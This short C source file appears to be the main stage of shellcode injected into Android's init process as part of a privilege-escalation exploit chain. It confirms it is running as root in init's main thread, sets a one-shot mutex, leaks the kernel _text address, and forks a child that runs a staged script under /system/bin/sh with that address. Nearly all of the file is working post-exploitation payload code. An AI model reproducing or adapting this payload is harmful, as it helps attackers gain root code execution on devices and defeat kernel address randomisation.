// SPDX-License-Identifier: GPL-3.0-or-later
// Init-domain shellcode main flow: one-shot mutex, kallsyms read, fork and
// hand the child to the shell-domain exec stage.
#include "syscall.h"

extern void read_text(char out[24]);
extern void run_shell(const char *shell, const char **argv);

static const char k_mutex[] = "/dev/dfn";
static const char k_shell[] = "/system/bin/sh";
static const char k_script[] = "/data/local/tmp/rw/boot_w1.sh";

void main(void) {
    if (SYS_getuid() != 0) return; // getuid() == 0
    if (SYS_gettid() != 1) return; // gettid() == 1 (init main thread)
    long m = SYS_openat(k_mutex, O_CREAT | O_EXCL | O_CLOEXEC, 0);
    if (m < 0) return; // already fired
    SYS_close(m);

    char kbuf[24];
    read_text(kbuf);

    long pid = SYS_clone(SIGCHLD, 0, 0, 0, 0); // fork
    if (pid != 0) return; // parent (init tid=1) or error: return to caller

    const char *argv[4];
    argv[0] = k_shell;
    argv[1] = k_script;
    argv[2] = kbuf; // 16-hex _text
    argv[3] = 0;
    run_shell(k_shell, argv);
}
